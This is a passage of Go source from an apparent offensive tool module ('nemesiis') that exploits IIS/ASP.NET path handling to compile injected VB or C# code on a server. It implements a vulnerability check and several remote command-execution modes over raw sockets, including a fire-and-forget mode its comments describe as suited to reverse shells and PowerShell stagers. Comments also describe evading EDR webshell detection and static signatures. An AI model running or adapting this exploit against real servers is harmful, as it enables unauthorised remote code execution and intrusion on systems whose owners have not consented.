		return ":CSCMD" + nonce + dq + ls + src + ls + "%23warning%20x"
	}
	return ""
}

// nemesBuildCSharpPath lays out the request path for the csharp technique.
// Shape parallels the universal VB one (cookieless /(X(A))/, "/..." traversal,
// "ssss…" PathInfo pad, "\.." to normalise Request.Path), but the parent count
// grows with the Microsoft.NET path depth. page is e.g.
// "Windows/Microsoft.NET/Framework64/v4.0.30319/Config/DefaultWsdlHelpGenerator.aspx".
// segment is the PRE-ENCODED C# segment from nemesBuildCSharpSegment.
func nemesBuildCSharpPath(page, basePath, segment string, dots, maxSegment int) (string, error) {
	// Segment must fit the http.sys budget. The segment is already percent-encoded
	// (each %E2%80%A8 counts as 9 ASCII chars on the wire); rune count == byte count.
	if err := nemesAssertSegment(segment, maxSegment); err != nil {
		return "", err
	}
	components := strings.Split(page, "/")
	parentCount := dots + len(components) + 2
	parents := strings.Repeat(`\..`, parentCount)
	pad := strings.Repeat("s", parentCount*3)
	return strings.TrimRight(basePath, "/") +
		"/(X(A))/" + segment +
		strings.Repeat("/...", dots) + "/" + page +
		"/" + pad + "/..?" + parents + "?x", nil
}

// nemesResolveTargets returns the pages to try this run (relative to C:\ or webroot).
func nemesResolveTargets(o nemesOptions) []string {
	if o.technique == "page" || o.technique == "page-cookieless" {
		return []string{""}
	}
	if o.technique == "csharp" {
		// C# technique: pinned Microsoft.NET/Config/DefaultWsdlHelpGenerator.aspx
		// pages. An operator override via o.winsxs (just a file name) still works —
		// treat it as a verbatim candidate path.
		if len(o.winsxs) > 0 {
			out := make([]string, 0, len(o.winsxs))
			for _, p := range o.winsxs {
				out = append(out, strings.ReplaceAll(p, "\\", "/"))
			}
			return out
		}
		return append([]string(nil), nemesCSharpPages...)
	}
	dirs := o.winsxs
	if len(dirs) == 0 {
		dirs = o.candidates
	}
	if len(dirs) == 0 {
		dirs = nemesWinsxsFull
	}
	out := make([]string, 0, len(dirs))
	for _, entry := range dirs {
		entry = strings.ReplaceAll(entry, "\\", "/")
		if strings.HasPrefix(entry, nemesWinsxsPrefix) || strings.Contains(entry, "/") {
			out = append(out, entry)
		} else {
			out = append(out, nemesWinsxsPrefix+entry+"/default.aspx")
		}
	}
	return out
}

// ---------------------------------------------------------------------------
// Raw-socket HTTP (byte-exact request line, like the desync probe)
// ---------------------------------------------------------------------------

// nemesRequest sends one GET with a byte-exact path over a raw socket and returns the
// status line and (de-chunked) body. It honours --rate, --timeout, --insecure,
// --tls-min, --proxy (http/https, via CONNECT) and any configured --header/--cookie.
func nemesRequest(st *httpStats, target, path string, extra map[string]string) (status, head string, body []byte, err error) {
	u, perr := nurl.Parse(target)
	if perr != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return "", "", nil, fmt.Errorf("target must be an http(s)://host[:port] URL")
	}
	tlsWanted := u.Scheme == "https"
	host := u.Hostname()
	port := u.Port()
	if port == "" {
		if tlsWanted {
			port = "443"
		} else {
			port = "80"
		}
	}
	hostPort := net.JoinHostPort(host, port)

	timeout := time.Duration(args.Timeout) * time.Second
	if timeout <= 0 {
		timeout = 15 * time.Second
	}

	// Build the header block. Host first, then defaults, then configured headers
	// (a configured Host overrides), then this request's extra headers.
	hostHdr := u.Host
	headers := map[string]string{
		"User-Agent":      pickUserAgent(),
		"Accept":          "*/*",
		"Accept-Encoding": "identity",
		"Connection":      "close",
	}
	for _, h := range args.Headers {
		name, value, isHost, herr := parseConfiguredHeader(h)
		if herr != nil {
			continue
		}
		if isHost {
			hostHdr = value
		} else {
			headers[name] = value
		}
	}
	if len(args.Cookies) > 0 {
		var cs []string
		for _, c := range args.Cookies {
			ck, cerr := parseConfiguredCookie(c)
			if cerr == nil {
				cs = append(cs, ck.Name+"="+ck.Value)
			}
		}
		if len(cs) > 0 {
			headers["Cookie"] = strings.Join(cs, "; ")
		}
	}
	for k, v := range extra {
		headers[k] = v
	}

	var sb strings.Builder
	sb.WriteString("GET " + path + " HTTP/1.1\r\n")
	sb.WriteString("Host: " + hostHdr + "\r\n")
	for k, v := range headers {
		sb.WriteString(k + ": " + v + "\r\n")
	}
	sb.WriteString("\r\n")
	raw := sb.String()

	// Count the probe against the scan's stats and respect the global rate limit.
	st.addRequests(1)
	delayRequest()

	conn, derr := nemesDial(hostPort, host, tlsWanted, timeout)
	if derr != nil {
		return "", "", nil, derr
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))

	if _, werr := conn.Write([]byte(raw)); werr != nil {
		return "", "", nil, fmt.Errorf("failed to send request: %w", werr)
	}

	buf := make([]byte, 65536)
	var out []byte
	for {
		n, re := conn.Read(buf)
		if n > 0 {
			out = append(out, buf[:n]...)
		}
		if re != nil || len(out) > 4*1024*1024 {
			break
		}
	}
	var respBody []byte
	head, respBody = nemesSplitResponse(out)
	status = "(no response)"
	if head != "" {
		status = strings.SplitN(head, "\r\n", 2)[0]
	}
	return status, head, respBody, nil
}

// nemesDial opens a TCP (optionally TLS) connection, tunnelling through an http/https
// proxy with CONNECT when --proxy is set so the exploit's byte-exact request reaches
// the origin unchanged (works through Burp). socks5/other proxies are ignored (direct).
func nemesDial(hostPort, serverName string, tlsWanted bool, timeout time.Duration) (net.Conn, error) {
	dialer := &net.Dialer{Timeout: timeout}

	var conn net.Conn
	var err error
	proxied := false
	if args.Proxy != "" {
		if pu, perr := nurl.Parse(args.Proxy); perr == nil && (pu.Scheme == "http" || pu.Scheme == "https") && pu.Host != "" {
			php := pu.Host
			if pu.Port() == "" {
				if pu.Scheme == "https" {
					php = net.JoinHostPort(pu.Hostname(), "443")
				} else {
					php = net.JoinHostPort(pu.Hostname(), "8080")
				}
			}
			conn, err = dialer.Dial("tcp", php)
			if err != nil {
				return nil, fmt.Errorf("proxy connect failed: %w", err)
			}
			if cerr := nemesProxyConnect(conn, hostPort, timeout); cerr != nil {
				conn.Close()
				return nil, cerr
			}
			proxied = true
		}
	}
	if !proxied {
		conn, err = dialer.Dial("tcp", hostPort)
		if err != nil {
			return nil, fmt.Errorf("connection to %s failed: %w", hostPort, err)
		}
	}

	if tlsWanted {
		tconn := tls.Client(conn, &tls.Config{
			InsecureSkipVerify: args.Insecure, // #nosec G402 — honours --insecure (default on)
			ServerName:         serverName,
			MinVersion:         tlsMinVersion(args.TLSMin),
		})
		_ = tconn.SetDeadline(time.Now().Add(timeout))
		if herr := tconn.Handshake(); herr != nil {
			conn.Close()
			return nil, fmt.Errorf("TLS handshake failed: %w", herr)
		}
		return tconn, nil
	}
	return conn, nil
}

// nemesProxyConnect opens a CONNECT tunnel through an already-dialled proxy.
func nemesProxyConnect(conn net.Conn, hostPort string, timeout time.Duration) error {
	_ = conn.SetDeadline(time.Now().Add(timeout))
	req := "CONNECT " + hostPort + " HTTP/1.1\r\nHost: " + hostPort + "\r\n\r\n"
	if _, err := conn.Write([]byte(req)); err != nil {
		return fmt.Errorf("proxy CONNECT failed: %w", err)
	}
	buf := make([]byte, 1)
	var resp []byte
	for !strings.Contains(string(resp), "\r\n\r\n") {
		n, err := conn.Read(buf)
		if n > 0 {
			resp = append(resp, buf[:n]...)
		}
		if err != nil {
			return fmt.Errorf("proxy CONNECT failed: %w", err)
		}
		if len(resp) > 8192 {
			break
		}
	}
	line := strings.SplitN(string(resp), "\r\n", 2)[0]
	if !strings.Contains(line, " 200 ") {
		return fmt.Errorf("proxy CONNECT refused: %s", line)
	}
	return nil
}

// nemesSplitResponse separates the head from the body and de-chunks a chunked body.
// nemesIsErrorPage returns true if the response body looks like an IIS/ASP.NET
// error page that echoes back the request URL. Such pages (status 400/404/500
// with "Detailed Error" enabled, or ASP.NET's "Server Error in Application.")
// contain the ORIGINAL request path somewhere in the body — and our per-run
// markers live inside that path, so a naive substring check mistakes the echo
// for a real compile+execute. Every detection in this module ANDs on
// !nemesIsErrorPage(body) and a 2xx status.
//
// The patterns are intentionally narrow: substrings only, UTF-8 safe, each one
// a chunk of text that never appears in a legitimate compiled page serving a
// marker.
func nemesIsErrorPage(status string, body []byte) bool {
	if !strings.Contains(status, " 2") { // not 2xx
		return true
	}
	lo := bytes.ToLower(body)
	for _, needle := range [][]byte{
		[]byte("<title>iis "),              // "<title>IIS 10.0 Detailed Error - 400 Bad Request</title>"
		[]byte("iis detailed error"),       // body header text on detailed-error pages
		[]byte("detailed error information"),
		[]byte("http error "),              // "HTTP Error 400.0"
		[]byte("server error in '"),        // ASP.NET yellow screen
		[]byte("requested url</div>"),      // specific label on the IIS error page
		[]byte("physical path</div>"),      // same
		[]byte("<h3>module</h3>"),           // IIS detailed error "Module" column
	} {
		if bytes.Contains(lo, needle) {
			return true
		}
	}
	return false
}

func nemesSplitResponse(raw []byte) (string, []byte) {
	idx := strings.Index(string(raw), "\r\n\r\n")
	if idx < 0 {
		return string(raw), nil
	}
	head := string(raw[:idx])
	body := raw[idx+4:]
	if strings.Contains(strings.ToLower(head), "transfer-encoding: chunked") {
		body = nemesDechunk(body)
	}
	return head, body
}

// nemesDechunk de-chunks a chunked body; on a malformed frame it returns the input.
func nemesDechunk(body []byte) []byte {
	var out []byte
	rest := body
	for len(rest) > 0 {
		i := strings.Index(string(rest), "\r\n")
		if i < 0 {
			return body
		}
		sizeLine := string(rest[:i])
		if semi := strings.IndexByte(sizeLine, ';'); semi >= 0 {
			sizeLine = sizeLine[:semi]
		}
		var size int
		if _, err := fmt.Sscanf(strings.TrimSpace(sizeLine), "%x", &size); err != nil {
			return body
		}
		if size == 0 {
			return out
		}
		start := i + 2
		if start+size > len(rest) {
			return body
		}
		out = append(out, rest[start:start+size]...)
		rest = rest[start+size:]
		if len(rest) >= 2 && rest[0] == '\r' && rest[1] == '\n' {
			rest = rest[2:]
		}
	}
	return out
}

// nemesSend wraps nemesRequest with one retry, mirroring the PoC's tolerance for
// middlebox-cut handshakes and connection resets.
func nemesSend(st *httpStats, target, path string, extra map[string]string) (string, string, []byte, error) {
	var lastErr error
	for i := 0; i < 2; i++ {
		status, head, body, err := nemesRequest(st, target, path, extra)
		if err == nil {
			return status, head, body, nil
		}
		lastErr = err
	}
	return "", "", nil, lastErr
}

// ---------------------------------------------------------------------------
// check / exec cores
// ---------------------------------------------------------------------------

type nemesCheckResult struct {
	vulnerable bool
	machine    string
	via        string // "body" | "header": which channel confirmed the hit
	landing    string // candidate that compiled the marker (on a hit)
	tried      int
	topStatus  string
	lastBody   string
}

// nemesCheck injects the marker payload at each candidate and reports the first hit.
// Two detection channels: the reassembled per-run body marker + machine name, and a
// per-run header the payload sets to the per-run nonce (survives a body-rewriting
// front end). Every identifier here is randomised per call, so a static signature
// on the previous call's bytes does not match this call's.
//
// For the csharp technique the body marker isn't split in halves (the C# payload is
// too tight for the "NEMESIIS-R"/"CE:" trick) and there's no response-header channel;
// the marker is one random string we match verbatim in the body.
func nemesCheck(st *httpStats, target string, o nemesOptions) nemesCheckResult {
	if o.technique == "csharp" {
		return nemesCheckCSharp(st, target, o)
	}
	var res nemesCheckResult
	m := nemesNewMarks()
	body := nemesPayloadText("check", nemesNeedsColon(o.technique), m)
	targets := nemesResolveTargets(o)
	headerNeedle := strings.ToLower(m.hdrName + ": " + m.hdrVal)

	counts := map[string]int{}
	netFails := 0
	styles := nemesStylesToTry(o.urlStyle)
	total := len(targets) * len(styles)
	idx := 0
	for _, targetRel := range targets {
		for _, style := range styles {
			idx++
			// Live status-bar signal: which landing page (family + short name) is being
			// tried, which URL style, and the queue position.
			styleTag := nemesTargetFamily(targetRel, o)
			if len(styles) > 1 {
				styleTag += "/" + style
			}
			nemesProgressSet(idx, total, styleTag, nemesShortTarget(targetRel, o))
			// The nonce lives inside the payload (the header line), so the trailing comment
			// is bare: pass "" as the per-request nonce.
			path, berr := nemesBuildPath(o, targetRel, body, "", style, m)
			if berr != nil {
				res.topStatus = berr.Error()
				continue
			}
			res.tried++
			status, head, payload, err := nemesSend(st, target, path, nil)
			traceLabel := styleTag + " " + nemesShortTarget(targetRel, o)
			if err != nil {
				nemesTrace(idx, total, traceLabel, path, "ERR: "+err.Error(), nil)
				netFails++
				if netFails >= 3 {
					res.topStatus = err.Error()
					return nemesCheckFinalise(res, counts)
				}
				continue
			}
			nemesTrace(idx, total, traceLabel, path, status, payload)
			netFails = 0
			text := string(payload)
			res.lastBody = text
			counts[status]++
			// Only consider a body hit when the response was NOT an error page:
			// IIS/ASP.NET detailed errors echo the request URL (which carries
			// the marker), so a naive substring match on a 400/500 body is a
			// false positive. 2xx + not-an-error-page is the honest signal.
			errorPage := nemesIsErrorPage(status, payload)
			if !errorPage {
				if sub := m.markRe.FindStringSubmatch(text); sub != nil {
					res.vulnerable, res.machine, res.via, res.landing = true, sub[1], "body", targetRel
					return res
				}
			}
			// Header channel: only trust it when the status is 2xx. 4xx/5xx
			// error pages can't carry a server-set custom header anyway (http.sys
			// writes its own response), so the gate is really about not treating
			// a request-echoing proxy as a hit.
			if strings.Contains(status, " 2") && strings.Contains(strings.ToLower(head), headerNeedle) {
				// Body was stripped/rewritten but the header channel survived.
				res.vulnerable, res.via, res.landing = true, "header", targetRel
				return res
			}
			if o.stopOnFirst {
				return nemesCheckFinalise(res, counts)
			}
		}
	}
	return nemesCheckFinalise(res, counts)
}

// nemesCheckCSharp runs the csharp technique's check against each of
// nemesCSharpPages: the C# segment writes a random marker to the body, which the
// client matches verbatim (no header channel — the C# payload is tighter than
// VB and skipping the header saves a Response.Headers() call). Everything else
// — raw socket, retries, status counts — mirrors the VB check.
func nemesCheckCSharp(st *httpStats, target string, o nemesOptions) nemesCheckResult {
	var res nemesCheckResult
	nonce := randAlnum(10)
	marker := randAlnum(12) // body marker: random so a URL-echoing error page can't forge it
	segment := nemesBuildCSharpSegment("check", marker, nonce, "", "")
	targets := nemesResolveTargets(o)
	counts := map[string]int{}
	netFails := 0

	total := len(targets)
	for i, targetRel := range targets {
		nemesProgressSet(i+1, total, "csharp "+nemesTargetFamily(targetRel, o), nemesShortTarget(targetRel, o))
		path, berr := nemesBuildPath(o, targetRel, segment, nonce, "plain", nil)
		if berr != nil {
			res.topStatus = berr.Error()
			continue
		}
		res.tried++
		status, _, payload, err := nemesSend(st, target, path, nil)
		traceLabel := "csharp " + nemesShortTarget(targetRel, o)
		if err != nil {
			nemesTrace(i+1, total, traceLabel, path, "ERR: "+err.Error(), nil)
			netFails++
			if netFails >= 3 {
				return nemesCheckFinalise(res, counts)
			}
			continue
		}
		nemesTrace(i+1, total, traceLabel, path, status, payload)
		netFails = 0
		res.lastBody = string(payload)
		counts[status]++
		// Honest csharp hit requires 2xx AND the marker in the body AND the
		// body isn't an IIS/ASP.NET error page. The detailed-error page for a
		// 400/404/500 on this very URL echoes the request path back (the marker
		// lives inside that path), so a bare "contains marker" matched every
		// IIS 10 with detailed errors on. See nemesIsErrorPage.
		if !nemesIsErrorPage(status, payload) && strings.Contains(string(payload), marker) {
			res.vulnerable, res.via, res.landing = true, "body", targetRel
			// No machine-name channel in the C# payload; leave Machine empty.
			return res
		}
		if o.stopOnFirst {
			return nemesCheckFinalise(res, counts)
		}
	}
	return nemesCheckFinalise(res, counts)
}

// nemesCheckFinalise picks the most-common status as topStatus and returns.
func nemesCheckFinalise(res nemesCheckResult, counts map[string]int) nemesCheckResult {
	top, best := "", 0
	for s, c := range counts {
		if c > best {
			top, best = s, c
		}
	}
	if res.topStatus == "" {
		res.topStatus = top
	}
	return res
}

// nemesTargetFamily names which family of WinSxS landing page a candidate belongs
// to, so the status bar shows meaningful variety ("webadmin" / "pswa" / "rdweb" /
// "sfn-pswa" / "sfn-rdweb"), not just a long opaque path or a repeating "universal".
// The URL mechanics are the same for all of them under the universal technique;
// only the page they land on differs, and that's what matters to the operator.
func nemesTargetFamily(targetRel string, o nemesOptions) string {
	switch o.technique {
	case "page":
		return "page"
	case "page-cookieless":
		return "page-ck"
	}
	lo := strings.ToLower(targetRel)
	switch {
	case strings.Contains(lo, "aspnet_webadmin"):
		return "webadmin"
	case strings.Contains(lo, "p..ccess-web"):
		return "pswa"
	case strings.Contains(lo, "ram-site") || strings.Contains(lo, "ram-media"):
		return "rdweb"
	case strings.Contains(lo, "mscf01~") || strings.Contains(lo, "msil_m~"):
		return "sfn-pswa"
	case strings.Contains(lo, "/amd488~") || strings.Contains(lo, "/amd417~") ||
		strings.Contains(lo, "/am14d8~") || strings.Contains(lo, "/am3668~"):
		return "sfn-rdweb"
	}
	return "winsxs"
}

// nemesShortTarget compresses a landing target for the status bar so a long WinSxS
// path doesn't blow past the terminal width.
func nemesShortTarget(targetRel string, o nemesOptions) string {
	if o.technique == "page" || o.technique == "page-cookieless" {
		if o.page != "" {
			return o.page
		}
		return "(page)"
	}
	// Universal: show just the leaf (page) and a hash-tail so the user can tell
	// different WinSxS builds apart.
	parts := strings.Split(targetRel, "/")
	if len(parts) < 2 {
		return targetRel
	}
	page := parts[len(parts)-1]
	dir := parts[len(parts)-2]
	if i := strings.LastIndexByte(dir, '_'); i > 0 && i < len(dir)-1 {
		dir = "…" + dir[i+1:]
	}
	return dir + "/" + page
}

// nemesExecResult holds one command execution outcome.
type nemesExecResult struct {
	ok       bool
	stdout   string
	stderr   string
	status   string
	tried    int
	viable   int
	lastBody string
	// Which technique actually ran. Equals o.technique for a direct call; for a
	// technique=auto sweep it reflects the leg that produced the final result
	// ("universal", or "csharp" if the universal leg missed entirely).
	landedTechnique string
	// For a csharp fallback the sweep may coerce execMode (temp → shell). This
	// records what actually ran so the header line and the JSON record match.
	landedExecMode string
}

// nemesBuildCmdline assembles the command line delivered through the cmd header.
// Includes the "cmd /c " prefix because the new spawn payload uses
// WScript.Shell.Run which executes the string as a command line directly (unlike
// the v1.91 .NET ProcessStartInfo("cmd", args) form that already pinned cmd.exe).
// Splits stdout/stderr into two randomised %TEMP% files (2>&1 is avoided —
// some EDRs flag it as a webshell) and appends an END marker so the read-back
// knows the command finished.
func nemesBuildCmdline(command string, m *nemesMarks) string {
	redirect := " > %TEMP%\\" + m.outFile + " 2> %TEMP%\\" + m.errFile
	return "cmd /c (" + command + ")" + redirect + " & echo " + m.endMark + ">>%TEMP%\\" + m.outFile
}

// nemesExec runs one command and returns its output. Two modes (o.execMode):
//   temp  (default): a spawn request starts the process and writes stdout/stderr to
//                    %TEMP%\o/%TEMP%\e, then a read request pulls them back. Captures
//                    both streams; two requests; leaves two temp files on disk.
//   shell          : a single request runs WScript.Shell.Exec (command in the X-Cmd
//                    header) and reflects stdout in the response body. One request,
//                    no disk artifacts; stdout only.
func nemesExec(st *httpStats, target string, o nemesOptions, command string, readRetries int, readDelay time.Duration) nemesExecResult {
	// Technique=auto: sweep universal (user's execMode) then csharp (coerced to
	// shell, the only exec payload csharp has). Fallback is the same ordering as
	// the check hook — a target that the check only lands via csharp (e.g. one
	// with a lowered UrlSegmentMaxLength that rejects the bigger universal
	// payload) still gets a working exec.
	if o.technique == "auto" {
		// Phase 1: universal with user's execMode.
		uni := o
		uni.technique = "universal"
		res := nemesExec(st, target, uni, command, readRetries, readDelay)
		if res.landedTechnique == "" {
			res.landedTechnique = "universal"
		}
		if res.landedExecMode == "" {
			res.landedExecMode = uni.execMode
		}
		if res.ok || res.viable > 0 {
			return res
		}

		// Phase 2: csharp shell. csharp has no VB temp payload; coerce to shell
		// when the user didn't explicitly pick an exec mode.
		cs := o
		cs.technique = "csharp"
		if cs.execMode == "" || cs.execMode == "temp" {
			cs.execMode = "shell"
		}
		csRes := nemesExec(st, target, cs, command, readRetries, readDelay)
		if csRes.landedTechnique == "" {
			csRes.landedTechnique = "csharp"
		}
		if csRes.landedExecMode == "" {
			csRes.landedExecMode = cs.execMode
		}
		if csRes.ok || csRes.viable > 0 {
			return csRes
		}

		// Phase 3: csharp inline (command embedded in the payload). ~13 bytes
		// smaller than shell per short command — the last resort for targets whose
		// edge rejects the 218-byte shell form but accepts the ~205-byte inline.
		// Only tried when the user didn't pin a non-inline exec mode.
		if cs.execMode == "shell" {
			inl := cs
			inl.execMode = "inline"
			inlRes := nemesExec(st, target, inl, command, readRetries, readDelay)
			if inlRes.landedTechnique == "" {
				inlRes.landedTechnique = "csharp"
			}
			if inlRes.landedExecMode == "" {
				inlRes.landedExecMode = inl.execMode
			}
			if inlRes.ok || inlRes.viable > 0 {
				return inlRes
			}
		}
		// Total miss across every phase: surface universal's status (more
		// informative — e.g. "400 Bad Request" vs csharp's "404 Not Found" on an
		// absent Microsoft.NET path).
		return res
	}
	switch o.execMode {
	case "shell":
		return nemesExecShell(st, target, o, command)
	case "psi":
		return nemesExecPsi(st, target, o, command)
	case "stage":
		return nemesExecStage(st, target, o, command)
	case "inline":
		return nemesExecInline(st, target, o, command)
	}
	var res nemesExecResult
	m := nemesNewMarks()
	colon := nemesNeedsColon(o.technique)
	spawnBody := nemesPayloadText("spawn", colon, m)
	readBody := nemesPayloadText("read", colon, m)
	cmdline := nemesBuildCmdline(command, m)
	targets := nemesResolveTargets(o)
	if readRetries < 1 {
		readRetries = 1
	}

	netFails := 0
	styles := nemesStylesToTry(o.urlStyle)
	total := len(targets) * len(styles)
	idx := 0
	for _, targetRel := range targets {
		for _, style := range styles {
			idx++
			styleTag := "exec/" + o.execMode + " " + nemesTargetFamily(targetRel, o)
			if len(styles) > 1 {
				styleTag += "/" + style
			}
			nemesProgressSet(idx, total, styleTag, nemesShortTarget(targetRel, o))
			res.tried++
			spawnPath, berr := nemesBuildPath(o, targetRel, spawnBody, uuidNonce(), style, m)
			if berr != nil {
				res.status = berr.Error()
				continue
			}
			status1, _, payload1, err := nemesSend(st, target, spawnPath, map[string]string{m.cmdHdr: cmdline})
			traceLabel := styleTag + " " + nemesShortTarget(targetRel, o)
			if err != nil {
				nemesTrace(idx, total, traceLabel+" (spawn)", spawnPath, "ERR: "+err.Error(), nil)
				netFails++
				res.status = err.Error()
				if netFails >= 3 {
					return res
				}
				continue
			}
			nemesTrace(idx, total, traceLabel+" (spawn)", spawnPath, status1, payload1)
			netFails = 0
			res.status = status1
			res.lastBody = string(payload1)

			// Only 200/500 mean the page compiled (500 = the "leading .." thrown after
			// compile; the process has already run by then). Skip anything else.
			if !strings.Contains(status1, " 200 ") && !strings.Contains(status1, " 500 ") {
				if o.stopOnFirst {
					return res
				}
				continue
			}
			res.viable++

			for attempt := 0; attempt < readRetries; attempt++ {
				readPath, rberr := nemesBuildPath(o, targetRel, readBody, uuidNonce(), style, m)
				if rberr != nil {
					res.status = rberr.Error()
					break
				}
				status2, _, payload2, rerr := nemesSend(st, target, readPath, nil)
				if rerr != nil {
					res.status = rerr.Error()
					break
				}
				text := string(payload2)
				if strings.Contains(text, m.endMark) {
					parts := strings.SplitN(text, m.endMark, 2)
					res.ok = true
					res.stdout = strings.TrimRight(parts[0], "\r\n")
					if len(parts) > 1 {
						res.stderr = strings.Trim(parts[1], "\r\n")
					}
					return res
				}
				if !strings.Contains(status2, " 200 ") {
					break
				}
				if readDelay > 0 {
					time.Sleep(readDelay)
				}
			}
			if o.stopOnFirst {
				return res
			}
		}
	}
	return res
}

// nemesExecShell is the single-request WScript.Shell exec: it reflects stdout in the
// body of the crafted request. A candidate that compiles and runs answers 200 (a 500
// means it compiled but the command raised an exception — there is no Try/Catch in
// this compact payload; use the temp mode for error detail).
func nemesExecShell(st *httpStats, target string, o nemesOptions, command string) nemesExecResult {
	var res nemesExecResult
	m := nemesNewMarks()
	targets := nemesResolveTargets(o)

	netFails := 0
	styles := nemesStylesToTry(o.urlStyle)
	total := len(targets) * len(styles)
	idx := 0
	for _, targetRel := range targets {
		for _, style := range styles {
			idx++
			styleTag := "exec/shell " + nemesTargetFamily(targetRel, o)
			if len(styles) > 1 {
				styleTag += "/" + style
			}
			nemesProgressSet(idx, total, styleTag, nemesShortTarget(targetRel, o))
			res.tried++
			nonce := uuidNonce()
			shellBody := nemesExecBody("shell", o, m, nonce, command)
			path, berr := nemesBuildPath(o, targetRel, shellBody, nonce, style, m)
			if berr != nil {
				res.status = berr.Error()
				continue
			}
			status, _, payload, err := nemesSend(st, target, path, map[string]string{m.shellHdr: command})
			traceLabel := styleTag + " " + nemesShortTarget(targetRel, o)
			if err != nil {
				nemesTrace(idx, total, traceLabel, path, "ERR: "+err.Error(), nil)
				netFails++
				res.status = err.Error()
				if netFails >= 3 {
					return res
				}
				continue
			}
			nemesTrace(idx, total, traceLabel, path, status, payload)
			netFails = 0
			res.status = status
			res.lastBody = string(payload)
			if strings.Contains(status, " 200 ") {
				res.ok = true
				res.viable++
				res.stdout = strings.TrimRight(string(payload), "\r\n")
				return res
			}
			if strings.Contains(status, " 500 ") {
				res.viable++ // compiled but the command raised; keep scanning other candidates
			}
			if o.stopOnFirst {
				return res
			}
		}
	}
	return res
}

// nemesExecPsi is the one-request stdout+stderr exec: like nemesExecShell, but the
// VB payload concatenates o.StdOut.ReadAll() + Chr(1) + o.StdErr.ReadAll() in the
// response body. 0x01 never appears in normal cmd output, so the client splits it
// cleanly. Captures stderr without a disk artifact (temp mode writes %TEMP%); the
// trade-off vs temp is that psi can't distinguish streams if the command itself
// emits a 0x01 byte (rare, e.g. a raw-binary redirect).
func nemesExecPsi(st *httpStats, target string, o nemesOptions, command string) nemesExecResult {
	var res nemesExecResult
	m := nemesNewMarks()
	targets := nemesResolveTargets(o)

	netFails := 0
	styles := nemesStylesToTry(o.urlStyle)
	total := len(targets) * len(styles)
	idx := 0
	for _, targetRel := range targets {
		for _, style := range styles {
			idx++
			styleTag := "exec/psi " + nemesTargetFamily(targetRel, o)
			if len(styles) > 1 {
				styleTag += "/" + style
			}
			nemesProgressSet(idx, total, styleTag, nemesShortTarget(targetRel, o))
			res.tried++
			nonce := uuidNonce()
			psiBody := nemesExecBody("psi", o, m, nonce, command)
			path, berr := nemesBuildPath(o, targetRel, psiBody, nonce, style, m)
			if berr != nil {
				res.status = berr.Error()
				continue
			}
			status, _, payload, err := nemesSend(st, target, path, map[string]string{m.shellHdr: command})
			traceLabel := styleTag + " " + nemesShortTarget(targetRel, o)
			if err != nil {
				nemesTrace(idx, total, traceLabel, path, "ERR: "+err.Error(), nil)
				netFails++
				res.status = err.Error()
				if netFails >= 3 {
					return res
				}
				continue
			}
			nemesTrace(idx, total, traceLabel, path, status, payload)
			netFails = 0
			res.status = status
			res.lastBody = string(payload)
			if strings.Contains(status, " 200 ") {
				res.ok = true
				res.viable++
				// v1.93: the Chr(1) separator costs too many bytes for the 260-byte
				// budget, so the psi payload concatenates stdout+stderr with nothing
				// between them. We can't tell the streams apart — surface both
				// together as stdout. For distinct streams use temp mode.
				res.stdout = strings.TrimRight(string(payload), "\r\n")
				return res
			}
			if strings.Contains(status, " 500 ") {
				res.viable++
			}
			if o.stopOnFirst {
				return res
			}
		}
	}
	return res
}

// nemesExecStage is fire-and-forget: WScript.Shell.Run(cmd,0,False) starts the
// command in a hidden window and does NOT wait for it to finish. The response is
// always "OK" (or a 500 on compile failure) — captures no output. Use for reverse
// shells, PowerShell stagers, or any long-running payload whose output goes to
// a callback channel (your listener) rather than back through HTTP.
func nemesExecStage(st *httpStats, target string, o nemesOptions, command string) nemesExecResult {
	var res nemesExecResult
	m := nemesNewMarks()
	targets := nemesResolveTargets(o)

	netFails := 0
	styles := nemesStylesToTry(o.urlStyle)
	total := len(targets) * len(styles)
	idx := 0
	for _, targetRel := range targets {
		for _, style := range styles {
			idx++
			styleTag := "exec/stage " + nemesTargetFamily(targetRel, o)
			if len(styles) > 1 {
				styleTag += "/" + style
			}
			nemesProgressSet(idx, total, styleTag, nemesShortTarget(targetRel, o))
			res.tried++
			nonce := uuidNonce()
			stageBody := nemesExecBody("stage", o, m, nonce, command)
			path, berr := nemesBuildPath(o, targetRel, stageBody, nonce, style, m)
			if berr != nil {
				res.status = berr.Error()
				continue
			}
			status, _, payload, err := nemesSend(st, target, path, map[string]string{m.shellHdr: command})
			traceLabel := styleTag + " " + nemesShortTarget(targetRel, o)
			if err != nil {
				nemesTrace(idx, total, traceLabel, path, "ERR: "+err.Error(), nil)
				netFails++
				res.status = err.Error()
				if netFails >= 3 {
					return res
				}
				continue
			}
			nemesTrace(idx, total, traceLabel, path, status, payload)
			netFails = 0
			res.status = status
			res.lastBody = string(payload)
			// Fire-and-forget: a successful dispatch echoes "OK".
			// v1.93 drops the explicit "OK" echo from the stage payload (saves bytes);
			// a 200 OK status alone means the command was dispatched.
			if strings.Contains(status, " 200 ") {
				res.ok = true
				res.viable++
				res.stdout = "[stage] command dispatched; output (if any) goes to your own listener"
				return res
			}
			if strings.Contains(status, " 500 ") {
				res.viable++
			}
			if o.stopOnFirst {
				return res
			}
		}
	}
	return res
}

// nemesExecInline is the csharp-only "command inlined in the payload" exec
// mode. Trades the fixed 30-byte 'Request.Headers["X-xxx"]' lookup for an
// inline string literal that grows with the command. ~205 bytes decoded for
// "whoami", ~30 bytes less than shell mode — just enough to slip past an
// edge that caps UrlSegmentMaxLength below 218 bytes.
//
// Only supports the csharp technique (universal has no inline VB form); the
// auto sweep's phase 3 falls back to it after phase-2 shell misses. A manual
// --nemesiis-technique universal --nemesiis-exec inline is rejected in CLI
// validation.
func nemesExecInline(st *httpStats, target string, o nemesOptions, command string) nemesExecResult {
	var res nemesExecResult
	m := nemesNewMarks()
	targets := nemesResolveTargets(o)

	netFails := 0
	styles := nemesStylesToTry(o.urlStyle)
	total := len(targets) * len(styles)
	idx := 0
	for _, targetRel := range targets {
		for _, style := range styles {
			idx++
			styleTag := "exec/inline " + nemesTargetFamily(targetRel, o)
			if len(styles) > 1 {
				styleTag += "/" + style
			}
			nemesProgressSet(idx, total, styleTag, nemesShortTarget(targetRel, o))
			res.tried++
			nonce := uuidNonce()
			body := nemesExecBody("inline", o, m, nonce, command)
			path, berr := nemesBuildPath(o, targetRel, body, nonce, style, m)
			if berr != nil {
				res.status = berr.Error()
				continue
			}
